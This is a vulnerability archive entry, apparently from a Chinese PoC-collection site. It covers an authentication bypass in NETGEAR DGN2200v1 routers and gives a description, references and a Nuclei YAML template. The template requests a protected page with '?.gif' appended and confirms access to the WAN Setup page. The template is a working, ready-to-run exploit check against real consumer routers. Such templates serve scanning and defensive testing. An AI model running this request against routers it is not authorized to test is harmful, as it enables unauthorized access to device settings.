---
title: 'netgear-router-auth-bypass: NETGEAR DGN2200v1 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: netgear
product: NETGEAR DGN2200v1
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-router-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/U6TQU4VClxIX9THL0UbrzUHBgvb0aCQVndnedEkjeAKZRBphSyNrB-qv3P_WUX7Gq8xkciXuskNSIdO5s4SxLYJ2HV-mn8PoKdfDeqfi24euqGTOi1TvVig
references:
- https://kb.netgear.com/27253/NETGEAR-Product-Vulnerability-Advisory-Authentication-Bypass-and-Information-Disclosure-on-Home-Routers
- https://securityaffairs.com/119574/hacking/netgear-flaws-router-takeover.html
- https://kb.netgear.com/30490/CVE-2015-8289-Authentication-Bypass-Using-an-Alternate-Path-or-Channel
- https://cxsecurity.com/issue/WLB-2013060038
- https://www.exploit-db.com/exploits/50099
- https://kb.netgear.com/000062646/Security-Advisory-for-Multiple-HTTPd-Authentication-Vulnerabilities-on-DGN2200v1
- https://www.microsoft.com/security/blog/2021/06/30/microsoft-finds-new-netgear-firmware-vulnerabilities-that-could-lead-to-identity-theft-and-full-system-compromise/
- https://www.youtube.com/watch?v=M4nO7D5TKgE
- https://beaglesecurity.com/blog/vulnerability/bypassing-authentication-on-netgear-routers.html
- https://www.exploit-db.com/exploits/31617
---

# netgear-router-auth-bypass: NETGEAR DGN2200v1 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U6TQU4VClxIX9THL0UbrzUHBgvb0aCQVndnedEkjeAKZRBphSyNrB-qv3P_WUX7Gq8xkciXuskNSIdO5s4SxLYJ2HV-mn8PoKdfDeqfi24euqGTOi1TvVig) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NETGEAR DGN2200v1
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NETGEAR DGN2200v1 router contains an authentication bypass vulnerability. It does not require authentication if a page has ".jpg", ".gif", or "ess_" substrings but matches the entire URL. Any page on the device can therefore be accessed, including those that require authentication, by appending a GET variable with the relevant substring.

## PoC

```yaml
id: netgear-router-auth-bypass

info:
  name: NETGEAR DGN2200v1 - Authentication Bypass
  author: gy741
  severity: high
  description: NETGEAR DGN2200v1 router contains an authentication bypass vulnerability. It does not require authentication if a page has ".jpg", ".gif", or "ess_" substrings but matches the entire URL. Any page on the device can therefore be accessed, including those that require authentication, by appending a GET variable with the relevant substring.
  reference:
    - https://www.microsoft.com/security/blog/2021/06/30/microsoft-finds-new-netgear-firmware-vulnerabilities-that-could-lead-to-identity-theft-and-full-system-compromise/
    - https://kb.netgear.com/000062646/Security-Advisory-for-Multiple-HTTPd-Authentication-Vulnerabilities-on-DGN2200v1
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 8.1
    cwe-id: CWE-287
  metadata:
    max-request: 2
  tags: netgear,auth-bypass,router,vuln

http:
  - raw:
      - |
        GET /WAN_wan.htm?.gif HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
      - |
        GET /WAN_wan.htm?.gif HTTP/1.1
        Host: {{Hostname}}
        Accept: */*

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<title>WAN Setup</title>"
# digest: 4a0a00473045022100cfc373ae5f9ea62d4ded050456957385abe171c95292b3b71cbb154190a3026402202881e1be1949691f22f9e58ebe07cf18da4fdd5b2eaf4c2a50144dc55d124181:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_netgear-router-auth-bypass-netgear-dgn2200v1-authentication-bypass.yaml`](../../pocs/2025/2025_netgear-router-auth-bypass-netgear-dgn2200v1-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/netgear-router-auth-bypass.yaml
- https://kb.netgear.com/27253/NETGEAR-Product-Vulnerability-Advisory-Authentication-Bypass-and-Information-Disclosure-on-Home-Routers
- https://securityaffairs.com/119574/hacking/netgear-flaws-router-takeover.html
- https://kb.netgear.com/30490/CVE-2015-8289-Authentication-Bypass-Using-an-Alternate-Path-or-Channel
- https://cxsecurity.com/issue/WLB-2013060038
- https://www.exploit-db.com/exploits/50099
- https://kb.netgear.com/000062646/Security-Advisory-for-Multiple-HTTPd-Authentication-Vulnerabilities-on-DGN2200v1
- https://www.microsoft.com/security/blog/2021/06/30/microsoft-finds-new-netgear-firmware-vulnerabilities-that-could-lead-to-identity-theft-and-full-system-compromise/
- https://www.youtube.com/watch?v=M4nO7D5TKgE
- https://beaglesecurity.com/blog/vulnerability/bypassing-authentication-on-netgear-routers.html
- https://www.exploit-db.com/exploits/31617
